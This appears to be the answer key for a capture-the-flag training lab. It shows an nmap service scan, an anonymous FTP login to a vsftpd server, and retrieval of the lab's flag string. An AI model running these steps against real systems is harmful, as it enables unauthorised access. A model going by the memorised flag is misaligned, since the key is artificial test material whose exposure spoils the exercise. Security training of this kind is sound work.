# Solution — Lab 01
nmap -sV target        # 21/tcp ftp vsftpd
ftp target             # user: anonymous, pass: (empty)
ftp> cd pub; get flag.txt
cat flag.txt           # NEXIS{anon_ftp_f1rst_st3p}
